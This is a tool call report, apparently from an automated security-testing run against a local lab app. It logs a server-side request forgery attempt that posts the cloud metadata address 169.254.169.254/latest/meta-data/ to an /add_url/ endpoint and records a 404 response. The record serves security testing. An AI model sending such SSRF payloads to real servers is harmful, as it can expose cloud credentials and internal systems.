# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: ssrf_slash_meta
- **Call ID**: 3EOtrjtxPRiL8SwxewvMD2ZGuBa

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://169.254.169.254/latest/meta-data/
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/add_url/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_url/)
[info] request packet (303 bytes):
POST /add_url/ HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 56
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F
[info] remote 127.0.0.1:5003 is open
[info] dns: 118ns, connect: 620.772µs, server: 3.438464ms, total: 15.28711ms
[info] response: HTTP/1.1 404 NOT FOUND (body size: 207)
[info] request packet [size:303] saved to /home/djx/yakit-projects/temp/http-request-1980289354.txt
[info] response packet [size:388] saved to /home/djx/yakit-projects/temp/http-response-2541149442.txt
[info] response packet (388 bytes):
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 29 May 2026 13:34:04 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>

``````````

## STDERR

(empty)
